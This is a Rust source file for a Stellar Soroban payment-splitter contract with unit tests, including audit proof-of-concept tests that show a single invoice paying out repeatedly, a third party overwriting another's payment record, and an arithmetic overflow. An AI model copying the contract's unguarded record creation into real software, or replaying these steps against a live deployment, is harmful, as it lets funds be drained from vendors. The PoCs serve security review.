#![no_std]
use soroban_sdk::{contract, contractimpl, contracttype, token, Address, Env, String};

/// ========================================
/// CONSTANTS FOR TTL MANAGEMENT
/// ========================================
///
/// PAYMENT SPLITTER TTL STRATEGY:
/// - Use instance().extend_ttl(threshold, extend_to) to extend ALL data
/// - New payments: extended ~200 days to allow time for settlement
/// - Completed payments: extended ~400 days for audit trail
///
/// RATIONALE:
/// - B2B payments can take days to weeks
/// - Completed payments need long retention for financial audit
/// - Audit requirements usually mandate 1-7 years of records

/// TTL threshold: extend if current TTL < this
const TTL_THRESHOLD: u32 = 50_000;

/// TTL extension amount: ~200 days
const TTL_EXTEND: u32 = 100_000;

/// Additional TTL for completed payments (audit trail)
/// ~400 days total for audit compliance
const COMPLETED_TTL_EXTEND: u32 = 200_000;

#[contracttype]
pub struct Payment {
    pub total_amount: i128,
    pub admin_amount: i128,
    pub collaborator_amount: i128,
    pub status: String,
    pub token_contract: Address,
    pub admin_address: Address,
    pub collaborator_address: Address,
    pub created_at: u64,
}

#[contract]
pub struct PaymentSplitter;

#[contractimpl]
impl PaymentSplitter {
    /// Create a new payment record with 70/30 split calculation.
    ///
    /// # Arguments
    /// * `admin` - The authorized admin address
    /// * `id` - Unique payment identifier
    /// * `total_amount` - Total amount in micro-units (amount * 10^decimals)
    /// * `token_contract` - Address of the token contract (USDC, XLM, etc.)
    /// * `admin_address` - Where to send the 70% share
    /// * `collaborator_address` - Where to send the 30% share
    ///
    /// # TTL
    /// Payment is stored with extended TTL (~200 days)
    ///
    /// # Returns
    /// The payment ID
    pub fn create_payment(
        env: Env,
        admin: Address,
        id: String,
        total_amount: i128,
        token_contract: Address,
        admin_address: Address,
        collaborator_address: Address,
    ) -> String {
        admin.require_auth();

        // Calculate split: admin gets 70%, collaborator gets remainder
        let admin_amt = (total_amount * 70) / 100;
        let collab_amt = total_amount - admin_amt;

        // Validate amounts
        if admin_amt <= 0 || collab_amt <= 0 {
            panic!("Payment amount too small for split");
        }

        let payment = Payment {
            total_amount,
            admin_amount: admin_amt,
            collaborator_amount: collab_amt,
            status: String::from_str(&env, "pending"),
            token_contract: token_contract.clone(),
            admin_address: admin_address.clone(),
            collaborator_address: collaborator_address.clone(),
            created_at: env.ledger().timestamp(),
        };

        env.storage().instance().set(&id, &payment);

        // Extend TTL for all instance storage (~200 days)
        env.storage()
            .instance()
            .extend_ttl(TTL_THRESHOLD, TTL_EXTEND);

        id
    }

    /// Execute the 70/30 split by transferring tokens to recipients.
    ///
    /// # SECURITY
    /// - Checks for re-execution (idempotent)
    /// - Updates status BEFORE transfer (checks-effects-interactions)
    /// - Validates amounts are positive
    ///
    /// # FLOW
    /// 1. Admin calls create_payment() - creates payment record
    /// 2. Admin transfers tokens TO this contract (or approves spending)
    /// 3. Admin calls execute_split() - distributes tokens
    ///
    /// # TTL
    /// Extends TTL to ~400 days for audit compliance
    pub fn execute_split(env: Env, admin: Address, id: String) -> (i128, i128) {
        // ========================================
        // 1. AUTHORIZATION CHECK
        // ========================================
        admin.require_auth();

        // ========================================
        // 2. LOAD AND VALIDATE PAYMENT (CHECKS)
        // ========================================
        let mut payment: Payment = env
            .storage()
            .instance()
            .get(&id)
            .expect("Payment not found");

        // Reentrancy guard: prevent double execution
        if payment.status == String::from_str(&env, "completed") {
            panic!("Payment already executed - cannot split again");
        }

        // Validate that payment was created by authorized admin
        if payment.admin_address != admin {
            panic!("Only the admin who created this payment can execute it");
        }

        // Validate amounts
        if payment.admin_amount <= 0 {
            panic!("Invalid admin amount: must be positive");
        }
        if payment.collaborator_amount <= 0 {
            panic!("Invalid collaborator amount: must be positive");
        }

        // ========================================
        // 3. UPDATE STATE FIRST (EFFECTS)
        // ========================================
        // Mark as completed BEFORE transfers to prevent reentrancy
        payment.status = String::from_str(&env, "completed");
        env.storage().instance().set(&id, &payment);

        // Extend TTL for audit trail (~400 days total)
        env.storage()
            .instance()
            .extend_ttl(TTL_THRESHOLD, COMPLETED_TTL_EXTEND);

        // ========================================
        // 4. TRANSFER TOKENS (INTERACTIONS)
        // ========================================
        let token_client = token::Client::new(&env, &payment.token_contract);

        // Transfer admin's 70% share
        token_client.transfer(&admin, &payment.admin_address, &payment.admin_amount);

        // Transfer collaborator's 30% share
        token_client.transfer(
            &admin,
            &payment.collaborator_address,
            &payment.collaborator_amount,
        );

        // ========================================
        // 5. RETURN RESULT
        // ========================================
        (payment.admin_amount, payment.collaborator_amount)
    }

    /// Get payment details by ID.
    pub fn get_payment(env: Env, id: String) -> Option<Payment> {
        env.storage().instance().get(&id)
    }

    /// Get payment status only.
    pub fn get_status(env: Env, id: String) -> Option<String> {
        env.storage()
            .instance()
            .get::<String, Payment>(&id)
            .map(|p| p.status)
    }

    /// Manually extend payment TTL.
    ///
    /// Extends ALL instance storage TTL by ~200 days.
    ///
    /// # Security
    /// Requires admin authorization to prevent unauthorized TTL extensions.
    pub fn extend_payment_ttl(env: Env, admin: Address) {
        admin.require_auth();

        env.storage()
            .instance()
            .extend_ttl(TTL_THRESHOLD, TTL_EXTEND);
    }

    /// Check if payment exists and hasn't expired.
    pub fn payment_exists(env: Env, id: String) -> bool {
        env.storage().instance().has(&id)
    }

    /// Calculate split amounts without creating payment.
    ///
    /// Useful for UI to show exact amounts before creating payment.
    pub fn calculate_split(total_amount: i128) -> (i128, i128) {
        let admin_amt = (total_amount * 70) / 100;
        let collab_amt = total_amount - admin_amt;
        (admin_amt, collab_amt)
    }
}

#[cfg(test)]
mod test {
    use super::*;
    use soroban_sdk::testutils::Address as _;
    use soroban_sdk::{contract, contractimpl, contracttype};

    #[test]
    fn test_create_payment() {
        let env = Env::default();
        let contract_id = env.register(PaymentSplitter, ());
        let client = PaymentSplitterClient::new(&env, &contract_id);

        let admin = Address::generate(&env);
        let token = Address::generate(&env);
        let admin_receiver = Address::generate(&env);
        let collaborator = Address::generate(&env);

        env.mock_all_auths();

        let payment_id = client.create_payment(
            &admin,
            &String::from_str(&env, "pay-001"),
            &1000000000,
            &token,
            &admin_receiver,
            &collaborator,
        );

        let payment = client
            .get_payment(&String::from_str(&env, "pay-001"))
            .unwrap();

        assert_eq!(payment.total_amount, 1000000000);
        assert_eq!(payment.admin_amount, 700000000);
        assert_eq!(payment.collaborator_amount, 300000000);
        assert_eq!(payment.status, String::from_str(&env, "pending"));
    }

    #[test]
    fn test_70_30_split_precision() {
        let env = Env::default();
        let contract_id = env.register(PaymentSplitter, ());
        let client = PaymentSplitterClient::new(&env, &contract_id);

        let admin = Address::generate(&env);
        let token = Address::generate(&env);
        let admin_receiver = Address::generate(&env);
        let collaborator = Address::generate(&env);

        env.mock_all_auths();

        // Test with prime number - remainder must go to collaborator
        client.create_payment(
            &admin,
            &String::from_str(&env, "pay-003"),
            &1234567891,
            &token,
            &admin_receiver,
            &collaborator,
        );

        let payment = client
            .get_payment(&String::from_str(&env, "pay-003"))
            .unwrap();

        assert_eq!(
            payment.admin_amount + payment.collaborator_amount,
            payment.total_amount,
            "Split amounts must sum to total"
        );
        assert_eq!(payment.admin_amount, (1234567891 * 70) / 100);
        assert_eq!(
            payment.collaborator_amount,
            1234567891 - payment.admin_amount
        );
    }

    #[test]
    fn test_extend_payment_ttl() {
        let env = Env::default();
        let contract_id = env.register(PaymentSplitter, ());
        let client = PaymentSplitterClient::new(&env, &contract_id);

        let admin = Address::generate(&env);
        let token = Address::generate(&env);
        let admin_receiver = Address::generate(&env);
        let collaborator = Address::generate(&env);

        env.mock_all_auths();

        client.create_payment(
            &admin,
            &String::from_str(&env, "pay-004"),
            &1000000000,
            &token,
            &admin_receiver,
            &collaborator,
        );

        client.extend_payment_ttl(&admin);

        assert!(client.payment_exists(&String::from_str(&env, "pay-004")));
    }

    // =============================================================
    // AUDIT PoC — mirrors EXACTLY what back/api/stellar-pay.ts does:
    //   create_payment(vendorPublic, id, amount, usdcContract,
    //                  companyAddress = VENDOR_PUBLIC, collaborator)
    //   execute_split(vendorPublic, id)          // same tx, back-to-back
    // The only authorization in either function is `require_auth()` on the
    // caller, so the vendor server key is enough to authorize both.
    // =============================================================
    #[contracttype]
    pub enum TK {
        Balance(Address),
        Log,
    }

    #[contract]
    pub struct MockToken;

    #[contractimpl]
    impl MockToken {
        pub fn mint(env: Env, to: Address, amount: i128) {
            to.require_auth();
            let k = TK::Balance(to);
            let c: i128 = env.storage().persistent().get(&k).unwrap_or(0);
            env.storage().persistent().set(&k, &(c + amount));
        }
        pub fn balance(env: Env, of: Address) -> i128 {
            env.storage().persistent().get(&TK::Balance(of)).unwrap_or(0)
        }
        pub fn n_transfers(env: Env) -> u32 {
            env.storage().persistent().get(&TK::Log).unwrap_or(0u32)
        }
        pub fn transfer(env: Env, from: Address, to: Address, amount: i128) {
            from.require_auth();
            // Real SAC semantics: a transfer to self is a no-op, not a mint.
            if from == to {
                return;
            }
            let kf = TK::Balance(from.clone());
            let kt = TK::Balance(to.clone());
            let f: i128 = env.storage().persistent().get(&kf).unwrap_or(0);
            let t: i128 = env.storage().persistent().get(&kt).unwrap_or(0);
            assert!(f >= amount, "MockToken: insufficient balance");
            env.storage().persistent().set(&kf, &(f - amount));
            env.storage().persistent().set(&kt, &(t + amount));
            let n: u32 = env.storage().persistent().get(&TK::Log).unwrap_or(0u32);
            env.storage().persistent().set(&TK::Log, &(n + 1));
        }
    }

    /// One call to the public endpoint == create_payment + execute_split.
    /// VENDOR_SECRET's public key signs (server-side key in stellar-pay.ts).
    fn simulate_public_endpoint(
        env: &Env,
        client: &PaymentSplitterClient,
        vendor: &Address,
        token: &Address,
        company: &Address,
        collaborator: &Address,
        id: &String,
        amount: i128,
    ) {
        client.create_payment(vendor, id, &amount, token, company, collaborator);
        client.execute_split(company, id);
    }

    #[test]
    fn audit_poc_same_invoice_pays_out_repeatedly() {
        let env = Env::default();
        let cid = env.register(PaymentSplitter, ());
        let client = PaymentSplitterClient::new(&env, &cid);
        let token = env.register(MockToken, ());
        let tok = MockTokenClient::new(&env, &token);

        let vendor = Address::generate(&env); // VENDOR_PUBLIC
        let collaborator = Address::generate(&env);
        let id = String::from_str(&env, "invoice-42");

        env.mock_all_auths();
        tok.mint(&vendor, &10_000_000i128); // 1 USDC of vendor float
        let start = tok.balance(&vendor);

        // Call #1 of the unauthenticated endpoint.
        simulate_public_endpoint(&env, &client, &vendor, &token, &vendor, &collaborator, &id, 1_000_000i128);
        let after1 = tok.balance(&collaborator);
        assert_eq!(after1, 300_000i128, "call 1: 30% paid out");

        // Call #2 — same invoiceId. Nothing rejects a repeat.
        simulate_public_endpoint(&env, &client, &vendor, &token, &vendor, &collaborator, &id, 1_000_000i128);
        let after2 = tok.balance(&collaborator);
        assert_eq!(after2, 600_000i128, "POC CONFIRMED: same invoice paid 30% TWICE");

        // Call #3 and #4 keep going until the vendor wallet is empty.
        simulate_public_endpoint(&env, &client, &vendor, &token, &vendor, &collaborator, &id, 1_000_000i128);
        simulate_public_endpoint(&env, &client, &vendor, &token, &vendor, &collaborator, &id, 1_000_000i128);
        let after4 = tok.balance(&collaborator);
        assert_eq!(after4, 1_200_000i128, "POC: 4 calls, 120% of the invoice paid out");
        assert_eq!(
            tok.balance(&vendor),
            start - 1_200_000i128,
            "POC: real value left the vendor wallet on every call"
        );
        assert_eq!(tok.n_transfers(), 8, "POC: 8 token transfers for a single invoice");
    }

    #[test]
    fn audit_poc_any_address_can_overwrite_a_foreign_payment_record() {
        let env = Env::default();
        let cid = env.register(PaymentSplitter, ());
        let client = PaymentSplitterClient::new(&env, &cid);
        env.mock_all_auths();

        let victim = Address::generate(&env);
        let token = Address::generate(&env);
        let id = String::from_str(&env, "invoice-99");

        client.create_payment(&victim, &id, &5_000_000i128, &token, &victim, &victim);
        assert_eq!(client.get_payment(&id).unwrap().admin_address, victim);

        // Unrelated third party overwrites it. No owner registry, no ACL:
        // instance storage is keyed only by `id`.
        let attacker = Address::generate(&env);
        client.create_payment(&attacker, &id, &7_000_000i128, &token, &attacker, &attacker);
        let p = client.get_payment(&id).unwrap();
        assert_eq!(p.admin_address, attacker, "POC: record hijacked");
        assert_eq!(p.total_amount, 7_000_000i128, "POC: amount overwritten");
    }

    #[test]
    #[should_panic(expected = "attempt to multiply with overflow")]
    fn audit_poc_i128_overflow_aborts_the_payment() {
        // release profile sets overflow-checks = true -> panic, whole tx aborts.
        let _ = PaymentSplitter::calculate_split(i128::MAX / 50);
    }

    #[test]
    fn test_calculate_split() {
        let (admin, collab) = PaymentSplitter::calculate_split(1000000000);
        assert_eq!(admin, 700000000);
        assert_eq!(collab, 300000000);

        let (admin2, collab2) = PaymentSplitter::calculate_split(99);
        assert_eq!(admin2 + collab2, 99);
        assert_eq!(admin2, 69);
        assert_eq!(collab2, 30);
    }
}
